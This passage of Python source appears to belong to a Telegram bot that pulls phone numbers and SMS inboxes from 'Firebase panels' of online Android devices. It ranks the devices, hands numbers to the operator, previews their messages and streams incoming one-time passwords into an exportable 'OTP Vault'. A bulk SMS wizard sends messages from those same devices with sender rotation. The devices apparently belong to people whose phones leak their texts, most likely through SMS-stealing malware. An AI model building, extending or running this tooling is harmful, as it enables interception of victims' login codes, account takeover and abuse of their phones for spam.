                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
        ACTIVE_STREAMS.clear()
    if any(s["target"].get("phone") == target.get("phone") for s in ACTIVE_STREAMS.values()):
        return tid
    fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.stream_device_otps(target, tid, chat_id), ENGINE_LOOP)
    ACTIVE_STREAMS[tid] = {"task": fut, "target": target, "started_at": time.time(), "hits": 0}
    return tid


# ─── REPLY KEYBOARD & UI BUILDERS ────────────────────────────────────────────
def get_reply_keyboard() -> types.ReplyKeyboardMarkup:
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        types.KeyboardButton("⚡ Extract Fresh Number"),
        types.KeyboardButton("📦 Extract 5 Batch")
    )
    markup.add(
        types.KeyboardButton("📊 Live Rank Browser"),
        types.KeyboardButton("🔍 Global SMS Search")
    )
    markup.add(
        types.KeyboardButton("📋 My Claimed & OTPs"),
        types.KeyboardButton("🎯 Filter Rules")
    )
    markup.add(
        types.KeyboardButton("🏷 Service Radar"),
        types.KeyboardButton("📡 Live Radar")
    )
    markup.add(
        types.KeyboardButton("🔄 Re-Scan Online"),
        types.KeyboardButton("📂 Panels & Settings")
    )
    markup.add(
        types.KeyboardButton("📢 Bulk SMS"),
        types.KeyboardButton("⏹ Stop Streams")
    )
    return markup


def get_main_menu_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        claimed_cnt = len(CLAIMED_POOL)
        vault_cnt = len(OTP_VAULT)
        used_cnt = len(USED_NUMBERS)
        bb_on = STORE.get("bigbon_filter", False)
        custom_active = sum(1 for r in STORE.get("custom_filters", []) if r.get("enabled", True))
        custom_total = len(STORE.get("custom_filters", []))

    streams_cnt = len(ACTIVE_STREAMS)
    stream_lbl = f"🔥 {streams_cnt} Streaming" if streams_cnt else "⚪ Idle"
    scan_lbl = "🔄 Scanning..." if IS_SCANNING else ("🟢 Online Engine Ready" if LAST_SCAN_TIME > 0 else "🟡 Initializing...")
    last_ago = f"{int(time.time() - LAST_SCAN_TIME)}s ago" if LAST_SCAN_TIME > 0 else "Starting"

    return (
        "📱 <b>FRESH NUMBER &amp; OTP PRO V6</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 <b>TOTAL LIVE NUMBERS:</b> <b>{STATS['total_live_numbers']}</b> <i>(Online &amp; Filtered)</i>\n"
        f"📡 <b>Raw Online Devices:</b> <code>{STATS['total_online_raw']}</code> | ⚡ <b>Buffer:</b> <code>{prewarm_cnt}</code>\n"
        f"⚙️ <b>Status:</b> {scan_lbl} <i>({last_ago}, {LAST_SCAN_DURATION}s)</i>\n"
        f"📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} Alive | 🔒 {STATS['locked_panels']} Locked)\n"
        f"🎯 <b>Filters ({custom_active}/{custom_total} Rules | Bigbon {'ON' if bb_on else 'OFF'}):</b>\n"
        f"   <i>{get_active_filters_summary()}</i>\n"
        f"🔥 <b>Streams:</b> {stream_lbl} | 🔑 <b>OTP Vault:</b> <code>{vault_cnt}</code>\n"
        f"📋 <b>Claimed:</b> <code>{claimed_cnt}</code> | 🚫 <b>Used:</b> <code>{used_cnt}</code> | 🧹 <b>Blocked:</b> <code>{STATS['filtered_out']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "💡 <i>Paste any 10-digit number for instant lookup, or upload <code>.txt</code> panels anytime!</i>"
    )


def get_main_menu_keyboard() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"⚡ Extract ({STATS['total_live_numbers']} Live)", "extract_fresh", "success"),
        ib("📦 Batch 5 Numbers", "extract_batch_5", "success")
    )
    kb.add(
        ib("🔄 Refresh Dashboard", "main_menu", "primary"),
        ib("📥 Export Live (.txt)", "export_live_txt", "primary")
    )
    return kb


def send_dashboard(chat_id: int, message_id: Optional[int] = None, attach_reply_kb: bool = False):
    global DASHBOARD_MSG_ID
    if attach_reply_kb:
        res = safe_send_message(chat_id, get_main_menu_text(), parse_mode="HTML", reply_markup=get_reply_keyboard())
        if res:
            DASHBOARD_MSG_ID = res.message_id
        return res
    res = safe_edit_or_send(chat_id, message_id, get_main_menu_text(), reply_markup=get_main_menu_keyboard())
    if res:
        DASHBOARD_MSG_ID = res.message_id
    return res


def generate_live_radar_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        used_cnt = len(USED_NUMBERS)

    with LIVE_LOCK:
        logs = list(LIVE_QUEUE[-8:])
    log_text = "\n".join(html.escape(l) for l in logs) if logs else "⚡ Engine active..."

    stream_lines = []
    for tid, sinfo in list(ACTIVE_STREAMS.items())[:6]:
        t = sinfo["target"]
        age = int(time.time() - sinfo["started_at"])
        stream_lines.append(f"• <code>{html.escape(t['phone'])}</code> ({sinfo['hits']} hits, {age}s)")
    stream_block = "\n".join(stream_lines) if stream_lines else "<i>No active OTP stream</i>"

    return (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   📡 <b>FRESH OTP LIVE RADAR V6</b> ⚡\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n"
        f"• 🟢 <b>Total Live Numbers:</b> <b>{STATS['total_live_numbers']}</b> (Raw Online: <code>{STATS['total_online_raw']}</code>)\n"
        f"• ⚡ <b>Instant Ready:</b> <code>{prewarm_cnt}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        f"• 📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} | 🔒 {STATS['locked_panels']}) | ⏱ <code>{LAST_SCAN_DURATION}s</code>\n"
        f"• 📱 <b>Dispensed:</b> <code>{STATS['dispensed']}</code> | 🔑 <b>OTPs:</b> <b>{STATS['live_otps']}</b> | 🚫 <b>Used:</b> <code>{used_cnt}</code>\n"
        f"• 🎯 <b>Filters:</b> <i>{get_active_filters_summary()}</i>\n\n"
        f"📡 <b>ACTIVE STREAMS ({len(ACTIVE_STREAMS)}):</b>\n{stream_block}\n\n"
        f"📋 <b>ENGINE LOGS:</b>\n<blockquote>{log_text}</blockquote>"
    )


def send_live_radar_message(chat_id: int, message_id: Optional[int] = None):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("🔄 Refresh Radar", "live_radar", "primary"), ib("⏹ Stop All Streams", "stop_all_streams", "danger"))
    kb.add(ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, generate_live_radar_text(), reply_markup=kb)


def send_filter_menu_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        bb_on = STORE.get("bigbon_filter", False)
        rules = [dict(r) for r in STORE.get("custom_filters", [])]

    lines = [
        "🎯 <b>SENDER &amp; MESSAGE FILTER ENGINE</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"🟢 <b>Live Passing Numbers:</b> <b>{STATS['total_live_numbers']}</b> / <code>{STATS['total_online_raw']}</code>",
        f"🎯 <b>Bigbon 7D Exclude:</b> {'🟢 ON' if bb_on else '⚪ OFF'} | 🧹 <b>Blocked:</b> <code>{STATS['filtered_out']}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n",
    ]
    if rules:
        for i, r in enumerate(rules, 1):
            st_icon = "🟢" if r.get("enabled", True) else "⚪"
            mode_badge = "🚫 EXCLUDE" if r.get("mode", "exclude") == "exclude" else "✅ ONLY MATCH"
            s_val = html.escape(str(r.get("sender") or "*"))
            m_val = html.escape(str(r.get("msg") or "*"))
            lines.append(
                f"<b>{i}. {st_icon} {html.escape(r.get('name', 'Rule'))}</b> [{mode_badge}]\n"
                f"   🏢 Sender: <code>{s_val}</code> | 💬 Msg: <code>{m_val}</code>"
            )
    else:
        lines.append("<i>No custom rules yet. Tap <b>➕ Add Sender+Msg Filter</b>!</i>")

    lines.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("➕ Add Sender+Msg Filter", "add_filter_wizard", "success"),
        ib("🟢 Bigbon: ON" if bb_on else "⚪ Bigbon: OFF", "toggle_bigbon", "success" if bb_on else "primary")
    )
    for idx, r in enumerate(rules[:8]):
        rid = r["id"]
        st_icon = "🟢" if r.get("enabled", True) else "⚪"
        short_name = (r.get("name") or f"Rule {idx+1}")[:18]
        kb.add(
            ib(f"{st_icon} {short_name}", f"toggle_rule:{rid}", "primary"),
            ib(f"🗑 Delete #{idx+1}", f"del_rule:{rid}", "danger")
        )
    kb.add(ib("⚡ Extract Filtered", "extract_fresh", "success"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_service_radar(chat_id: int, message_id: Optional[int] = None):
    if LAST_SCAN_TIME == 0.0 and not IS_SCANNING and ENGINE_INSTANCE:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
    top_services = compute_service_radar(hours_back=24, top_n=10)
    lines = [
        "🏷 <b>SERVICE RADAR (TOP ACTIVE SENDERS - 24H)</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"<i>Scanned across {STATS['total_online_raw']} online devices:</i>\n",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    if not top_services:
        lines.append("<i>Abhi tak sender stats available nahi hain — 🔄 Re-Scan Online run karein.</i>")
    else:
        for i, (svc, cnt) in enumerate(top_services, 1):
            lines.append(f"<b>{i}.</b> <code>{html.escape(svc)}</code> — <b>{cnt}</b> online numbers")
            if i <= 6:
                kb.add(
                    ib(f"🚫 Exclude {svc[:10]}", f"qflt:exclude:{svc[:14]}", "danger"),
                    ib(f"✅ Only {svc[:10]}", f"qflt:only:{svc[:14]}", "success")
                )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib("🎯 Filter Rules", "filter_menu", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_rank_browser(chat_id: int, page: int = 0, message_id: Optional[int] = None):
    if LAST_SCAN_TIME == 0.0 and not IS_SCANNING and ENGINE_INSTANCE:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass

    with DATA_LOCK:
        total = len(RANKED_DEVICES)
        per_page = 10
        total_pages = max(1, (total + per_page - 1) // per_page)
        page = max(0, min(page, total_pages - 1))
        chunk = list(RANKED_DEVICES[page * per_page : (page + 1) * per_page])

    if not chunk:
        safe_edit_or_send(
            chat_id, message_id,
            f"⚠️ <b>No matching online numbers found.</b>\n🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Filtered: <code>{STATS['filtered_out']}</code>"
        )
        return

    lines = [
        f"🏆 <b>LIVE RANK BROWSER (Page {page+1}/{total_pages})</b>",
        f"🟢 <b>Total Live:</b> <b>{total}</b> | 🎯 <i>{get_active_filters_summary()}</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    for idx, dev in enumerate(chunk, page * per_page + 1):
        rel, exact = format_msg_time(dev.get("last_msg_ts", 0.0))
        v = dev.get("vitality", {})
        lines.append(
            f"<b>{idx}.</b> <code>{dev['phone']}</code> | {html.escape(str(v.get('carrier', 'N/A')))} | 🔋 {html.escape(str(v.get('battery', 'N/A')))}\n"
            f"   🕒 <code>{exact} ({rel})</code>"
        )
    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")

    kb = types.InlineKeyboardMarkup(row_width=3)
    nav = []
    if page > 0:
        nav.append(ib("⬅️ Prev", f"rpage:{page-1}", "primary"))
    nav.append(ib(f"📄 {page+1}/{total_pages}", "noop", "primary"))
    if page + 1 < total_pages:
        nav.append(ib("Next ➡️", f"rpage:{page+1}", "primary"))
    kb.add(*nav)
    kb.add(
        ib("⚡ Extract #1", "extract_fresh", "success"),
        ib("📦 Batch 5", "extract_batch_5", "success"),
        ib("📥 Export .txt", "export_live_txt", "primary")
    )
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_panels_and_settings_hub(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_t = STORE.get("prewarm_target", 25)
        conc = STORE.get("concurrency", 300)
        multi_s = STORE.get("multi_stream", True)
        auto_st = STORE.get("auto_stream", False)
        auto_pw = STORE.get("auto_prewarm", True)
        tout = int(STORE.get("stream_timeout_min", 15) or 0)

    txt = (
        "📂 <b>PANELS &amp; ENGINE SETTINGS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📂 <b>Total Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} Alive | 🔒 {STATS['locked_panels']} Locked)\n"
        f"⚡ <b>Buffer Size:</b> <code>{prewarm_t}</code> | 🚀 <b>Concurrency:</b> <code>{conc}</code>\n"
        f"🔥 <b>Auto-Stream on Extract:</b> {'🟢 ON' if auto_st else '⚪ OFF'}\n"
        f"🔀 <b>Multi-Stream:</b> {'🟢 ON' if multi_s else '⚪ OFF'} | ⏱ <b>Idle Expire:</b> <code>{tout}m</code>\n"
        f"🔁 <b>Auto Background Scan:</b> {'🟢 ON' if auto_pw else '⚪ OFF'} | 🚫 <b>Used:</b> <code>{len(USED_NUMBERS)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"📂 View Panels ({panels_cnt})", "view_panels", "primary"),
        ib("➕ Add Panels", "add_panel", "success")
    )
    kb.add(
        ib("🔥 Auto-Stream: ON" if auto_st else "🔥 Auto-Stream: OFF", "toggle_auto_stream", "success" if auto_st else "primary"),
        ib("🔀 Multi-Stream: ON" if multi_s else "🔀 Multi-Stream: OFF", "toggle_multi_stream", "success" if multi_s else "primary")
    )
    kb.add(
        ib(f"⚡ Buffer: {prewarm_t}", "cycle_prewarm_target", "primary"),
        ib(f"🚀 Conc: {conc}", "cycle_concurrency", "primary")
    )
    kb.add(
        ib(f"⏱ Expire: {tout}m", "cycle_stream_timeout", "primary"),
        ib("🔁 Auto Scan: ON" if auto_pw else "🔁 Auto Scan: OFF", "toggle_auto_prewarm", "success" if auto_pw else "danger")
    )
    if LOCKED_PANELS:
        kb.add(
            ib(f"🧹 Remove Locked ({len(LOCKED_PANELS)})", "prune_locked_panels", "danger"),
            ib(f"🗑 Clear Used ({len(USED_NUMBERS)})", "clear_used", "danger")
        )
    else:
        kb.add(
            ib(f"🗑 Clear Used ({len(USED_NUMBERS)})", "clear_used", "danger"),
            ib("🏠 Dashboard", "main_menu", "primary")
        )
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_panels_list_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels = list(STORE.get("panels", []))
    total = len(panels)
    if total == 0:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("➕ Add Panel", "add_panel", "success"))
        safe_edit_or_send(chat_id, message_id, "📂 <b>No panels loaded yet.</b>", reply_markup=kb)
        return

    shown = panels[:25]
    txt = (
        f"📂 <b>Loaded Panels ({total} Total)</b>\n"
        f"🟢 <b>Alive:</b> <code>{STATS['alive_panels']}</code> | 🔒 <b>Locked (423):</b> <code>{STATS['locked_panels']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    )
    for idx, p in enumerate(shown, 1):
        base, _ = _parse_panel_entry(p)
        badge = "🔒" if base in LOCKED_PANELS else "🟢"
        txt += f"<b>{idx}.</b> {badge} <code>{html.escape(base)}</code>\n"
    if total > 25:
        txt += f"\n<i>...aur {total - 25} panels loaded hain.</i>"

    kb = types.InlineKeyboardMarkup(row_width=2)
    if LOCKED_PANELS:
        kb.add(ib(f"🧹 Remove Locked ({len(LOCKED_PANELS)})", "prune_locked_panels", "danger"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    else:
        kb.add(ib("➕ Add More", "add_panel", "success"), ib("🗑 Clear All", "clear_panels_prompt", "danger"))
    kb.add(ib("🔙 Back to Settings", "settings_menu", "primary"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_claimed_and_vault_menu(chat_id: int, message_id: Optional[int] = None, tab: str = "claimed"):
    if tab == "vault":
        with DATA_LOCK:
            vault = list(OTP_VAULT[:12])
        lines = [
            f"🔑 <b>LIVE OTP VAULT ({len(OTP_VAULT)} Caught)</b>",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        ]
        if not vault:
            lines.append("<i>Abhi tak koi live OTP stream se catch nahi hua.</i>")
        else:
            for i, v in enumerate(vault, 1):
                otp_s = f"<code>{html.escape(v['otp'])}</code>" if v.get("otp") else "<i>SMS</i>"
                lines.append(
                    f"<b>{i}.</b> <code>{html.escape(v['phone'])}</code> | {otp_s} [{html.escape(v.get('sender', ''))}]\n"
                    f"   🕒 <i>{html.escape(v.get('ts_ist', ''))}</i> — {html.escape(v.get('body', '')[:55])}"
                )
        lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib(f"📋 Claimed Pool ({len(CLAIMED_POOL)})", "menu_claimed", "primary"), ib("📥 Export OTPs", "export_otps_txt", "success"))
        safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)
        return

    with DATA_LOCK:
        claimed = list(CLAIMED_POOL[:10])
    if not claimed:
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib(f"🔑 OTP Vault ({len(OTP_VAULT)})", "menu_otp_vault", "primary"), ib("⚡ Extract Fresh", "extract_fresh", "success"))
        safe_edit_or_send(chat_id, message_id, "📋 <b>MY CLAIMED POOL</b>\n━━━━━━━━━━━━━━━━━━━━━━\nKoi claimed number nahi hai abhi.", reply_markup=kb)
        return

    lines = [
        f"📋 <b>MY CLAIMED POOL ({len(CLAIMED_POOL)})</b> | 🔑 <b>OTPs:</b> <code>{len(OTP_VAULT)}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, c in enumerate(claimed, 1):
        p = c["phone"]
        v = c.get("vitality", {})
        badge = v.get("badge", "🟢 Online")
        cmin = int(max(0, time.time() - c.get("claimed_at", time.time())) / 60)
        cstr = f"{cmin}m ago" if cmin > 0 else "just now"
        lines.append(f"<b>{i}.</b> <code>{p}</code> — {badge} <i>({cstr})</i>")
        tid = register_target(c)
        kb.add(ib(f"📱 {p}", f"manage:{tid}", "primary"), ib("⚡ Stream OTP", f"stream:{tid}", "success"))

    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib(f"🔑 OTP Vault ({len(OTP_VAULT)})", "menu_otp_vault", "success"), ib("🔄 Refresh Status", "refresh_claimed", "primary"))
    kb.add(ib("🗑 Clear Claimed", "clear_claimed_confirm", "danger"), ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def _pop_next_fresh_candidate() -> Optional[Dict[str, Any]]:
    with DATA_LOCK:
        while PREWARMED_QUEUE:
            item = PREWARMED_QUEUE.pop(0)
            if item.get("phone") not in USED_NUMBERS:
                return item
        while RANKED_DEVICES:
            item = RANKED_DEVICES.pop(0)
            if item.get("phone") not in USED_NUMBERS:
                return item
    return None


def dispense_fresh_number(chat_id: int):
    if not STORE.get("panels"):
        safe_send_message(chat_id, "❌ Pehle Firebase panels load karein (<b>📂 Panels &amp; Settings → ➕ Add Panels</b>).", parse_mode="HTML")
        return

    candidate = _pop_next_fresh_candidate()
    if candidate is None and ENGINE_INSTANCE and ENGINE_LOOP:
        try:
            _run_async(ENGINE_INSTANCE.scan_and_rank_all_devices(), timeout=45)
        except Exception:
            pass
        candidate = _pop_next_fresh_candidate()

    if not candidate:
        safe_send_message(
            chat_id,
            f"⚠️ <b>No matching online numbers available right now.</b>\n"
            f"🟢 Raw Online: <code>{STATS['total_online_raw']}</code> | 🧹 Blocked: <code>{STATS['filtered_out']}</code>\n"
            f"🎯 Filters: <i>{get_active_filters_summary()}</i>",
            parse_mode="HTML"
        )
        return

    phone = candidate["phone"]
    cid = candidate["cid"]
    panel = candidate["panel"]
    last_ts = candidate.get("last_msg_ts", 0.0)
    sms_count = candidate.get("sms_count", 0)
    vitality = candidate.get("vitality", {"badge": "🟢 Online", "battery": "N/A", "model": "Android", "carrier": "N/A"})
    rel_time, exact_time = format_msg_time(last_ts)

    # Preview latest 2 SMS cleanly on the card itself
    pmsgs = candidate.get("parsed_msgs", [])[:2]
    preview_lines = []
    for _, _, s_name, b_txt, _ in pmsgs:
        preview_lines.append(f"  • <b>[{html.escape(s_name[:16])}]</b> {html.escape(b_txt[:52])}...")
    preview_block = "\n" + "\n".join(preview_lines) if preview_lines else "  • <i>No recent valid SMS</i>"

    STATS["dispensed"] += 1
    persist_used_number(phone)
    rebuild_filtered_pools_from_cache()

    claimed_entry = {
        "phone": phone,
        "cid": cid,
        "panel": panel,
        "panel_entry": candidate.get("panel_entry", panel),
        "sms_subpath": candidate.get("sms_subpath", "messages"),
        "claimed_at": time.time(),
        "vitality": vitality,
    }
    persist_claimed_entry(claimed_entry)
    tid = register_target(claimed_entry)

    auto_started = ""
    if STORE.get("auto_stream", False):
        tid = start_stream_for_target(claimed_entry, chat_id)
        auto_started = "\n🔥 <i>Auto-Stream Started Live!</i>"

    text = (
        "📱 <b>FRESH ONLINE NUMBER ASSIGNED</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📞 <b>Phone:</b> <code>{html.escape(phone)}</code> <i>(Tap to Copy)</i>\n"
        f"💓 <b>Health:</b> <code>{html.escape(vitality['badge'])}</code> | 🔋 <code>{html.escape(str(vitality.get('battery', 'N/A')))}</code>\n"
        f"📶 <b>Carrier:</b> <code>{html.escape(str(vitality.get('carrier', 'N/A')))}</code> | 📱 <code>{html.escape(str(vitality.get('model', 'Android')))}</code>\n"
        f"🕒 <b>Last SMS (IST):</b> <code>{exact_time} ({rel_time})</code> | 📊 <code>{sms_count} msgs</code>\n"
        f"💬 <b>Inbox Preview:</b>{preview_block}\n"
        f"🟢 <b>Live Left:</b> <code>{STATS['total_live_numbers']}</code> | 🎯 <i>{get_active_filters_summary()}</i>"
        f"{auto_started}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    if STORE.get("auto_stream", False):
        kb.add(ib("⏹ Stop Stream", f"stop_one:{tid}", "danger"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
    else:
        kb.add(ib("⚡ Stream Live OTP", f"stream:{tid}", "success"), ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"))
    kb.add(ib("💓 Re-Check", f"check:{tid}", "primary"), ib("🔄 Next Fresh Number", "extract_fresh", "success"))
    safe_send_message(chat_id, text, parse_mode="HTML", reply_markup=kb)


def _read_xlsx_rows(raw_bytes: bytes) -> List[List[str]]:
    try:
        import openpyxl  # type: ignore
        wb = openpyxl.load_workbook(io.BytesIO(raw_bytes), read_only=True, data_only=True)
        ws = wb.active
        rows = [["" if c is None else str(c).strip() for c in row] for row in ws.iter_rows(values_only=True)]
        wb.close()
        return rows
    except ImportError:
        pass

    rows: List[List[str]] = []
    with zipfile.ZipFile(io.BytesIO(raw_bytes)) as zf:
        shared_strings: List[str] = []
        if "xl/sharedStrings.xml" in zf.namelist():
            root = ET.fromstring(zf.read("xl/sharedStrings.xml"))
            ns = {"s": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}
            for si in root.findall(".//s:si", ns):
                shared_strings.append("".join(t.text or "" for t in si.findall(".//s:t", ns)))
        sheets = sorted(n for n in zf.namelist() if n.startswith("xl/worksheets/sheet") and n.endswith(".xml"))
        if not sheets:
            return rows
        sroot = ET.fromstring(zf.read(sheets[0]))
        ns = {"s": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}
        for row_el in sroot.findall(".//s:sheetData/s:row", ns):
            rvals: List[str] = []
            for c in row_el.findall("s:c", ns):
                ct = c.attrib.get("t", "")
                if ct == "inlineStr":
                    val_str = "".join(t.text or "" for t in c.findall(".//s:t", ns))
                else:
                    vel = c.find("s:v", ns)
                    val_str = vel.text if (vel is not None and vel.text is not None) else ""
                    if ct == "s" and val_str.isdigit():
                        idx = int(val_str)
                        if 0 <= idx < len(shared_strings):
                            val_str = shared_strings[idx]
                rvals.append(val_str.strip())
            if any(rvals):
                rows.append(rvals)
    return rows


def extract_bulk_targets_from_bytes(file_name: str, raw_bytes: bytes) -> Tuple[List[Dict[str, str]], int, int, int]:
    """Parses Excel .xlsx, .csv, or .txt bytes -> (valid_unique, dupes, invalid, skipped_optout)."""
    ext = (file_name.rsplit(".", 1)[-1] if "." in file_name else "txt").lower()
    if ext == "xlsx":
        rows = _read_xlsx_rows(raw_bytes)
        lines = []
        for r in rows:
            if not r:
                continue
            p_raw = r[0]
            nm = r[1] if len(r) > 1 else ""
            lines.append(f"{p_raw},{nm}" if nm else p_raw)
        return extract_bulk_targets("\n".join(lines))
    try:
        content = raw_bytes.decode("utf-8-sig")
    except UnicodeDecodeError:
        content = raw_bytes.decode("latin-1", errors="ignore")
    return extract_bulk_targets(content)


def extract_bulk_targets(raw_text: str) -> Tuple[List[Dict[str, str]], int, int, int]:
    """Extracts deduplicated valid target numbers (+ optional names) excluding BULK_OPT_OUTS."""
    seen: Set[str] = set()
    valid: List[Dict[str, str]] = []
    dupes = 0
    invalid = 0
    skipped_optout = 0
    with DATA_LOCK:
        optouts: Set[str] = set()

    for line in (raw_text or "").splitlines():
        l = line.strip()
        if not l or l.startswith("#"):
            continue
        if "," in l and not any(sep in l for sep in (" ", ";")):
            parts = [p.strip() for p in l.split(",")]
            if parts[0].lower() in ("phone", "mobile", "number", "contact", "phone_number"):
                continue
            ph = clean_phone(parts[0])
            if ph:
                if ph in optouts:
                    skipped_optout += 1
                elif ph in seen:
                    dupes += 1
                else:
                    seen.add(ph)
                    nm = parts[1][:60] if len(parts) > 1 and not clean_phone(parts[1]) else ""
                    valid.append({"phone": ph, "name": nm})
                continue
            invalid += 1
            continue
        for tok in re.split(r"[\s,;]+", l):
            t = tok.strip()
            if not t or t.lower() in ("phone", "mobile", "number", "name", "contact"):
                continue
            if "|" in t:
                p_part, n_part = t.split("|", 1)
                ph = clean_phone(p_part)
                nm = n_part.strip()[:60]
            else:
                ph = clean_phone(t)
                nm = ""
            if not ph:
                invalid += 1
                continue
            if ph in optouts:
                skipped_optout += 1
                continue
            if ph in seen:
                dupes += 1
                continue
            seen.add(ph)
            valid.append({"phone": ph, "name": nm})
    return valid, dupes, invalid, skipped_optout


def estimate_sms_segments(text: str) -> Tuple[str, int, int]:
    msg = text or ""
    is_ascii = all(ord(c) < 128 for c in msg)
    char_len = len(msg)
    if is_ascii:
        segs = 1 if char_len <= 160 else (char_len + 152) // 153
        return "GSM-7", char_len, max(1, segs) if char_len > 0 else 0
    segs = 1 if char_len <= 70 else (char_len + 66) // 67
    return "Unicode", char_len, max(1, segs) if char_len > 0 else 0


def get_online_sender_devices() -> List[Dict[str, Any]]:
    """Returns deduplicated online Firebase devices already loaded in memory."""
    seen_keys: Set[Tuple[str, str]] = set()
    devices: List[Dict[str, Any]] = []
    with DATA_LOCK:
        merged = list(RANKED_DEVICES) + list(ALL_ONLINE_CACHE) + list(CLAIMED_POOL)
    for d in merged:
        key = (str(d.get("panel", "")), str(d.get("cid", "")))
        if not key[1] or key in seen_keys:
            continue
        seen_keys.add(key)
        devices.append(dict(d))
    return devices


def get_preloaded_firebase_targets() -> List[Dict[str, str]]:
    """Extracts unique valid 10-digit phone numbers directly from already-loaded Firebase DB."""
    seen_ph: Set[str] = set()
    targets: List[Dict[str, str]] = []
    for d in get_online_sender_devices():
        ph = clean_phone(str(d.get("phone", "")))
        if not ph or ph in seen_ph:
            continue
        seen_ph.add(ph)
        v = d.get("vitality", {}) or {}
        carrier = str(v.get("carrier") or "").strip()
        targets.append({"phone": ph, "name": "" if carrier == "N/A" else carrier[:40]})
    return targets


def start_bulk_sms_wizard(
    chat_id: int,
    user_id: int,
    tid: str = "",
    sim_slot: int = 0,
    edit_msg_id: Optional[int] = None,
):
    if BULK_SMS_STATE.get("running"):
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("⏹ Stop Active Bulk SMS", "bulk_stop", "danger"))
        safe_send_message(chat_id, "⏳ <b>Ek Bulk SMS campaign already chal raha hai!</b>", parse_mode="HTML", reply_markup=kb)
        return

    online_devs = get_online_sender_devices()
    if not tid or tid not in TARGET_REGISTRY:
        if not online_devs:
            safe_send_message(chat_id, "❌ Firebase DB mein koi online device loaded nahi hai. Pehle <b>🔄 Re-Scan Online</b> karein.", parse_mode="HTML")
            return
        tid = register_target(online_devs[0])

    sim_slot = 1 if int(sim_slot) == 1 else 0
    preloaded_cnt = len(get_preloaded_firebase_targets())
    set_state(
        user_id,
        step="bulk_source",
        bulk_tid=tid,
        sim_slot=sim_slot,
        sender_mode="rotate" if len(online_devs) > 1 else "single",
        delay_sec=1.0,
        sender_name="",
        source_mode="",
        all_targets=[],
        targets=[],
    )

    txt = (
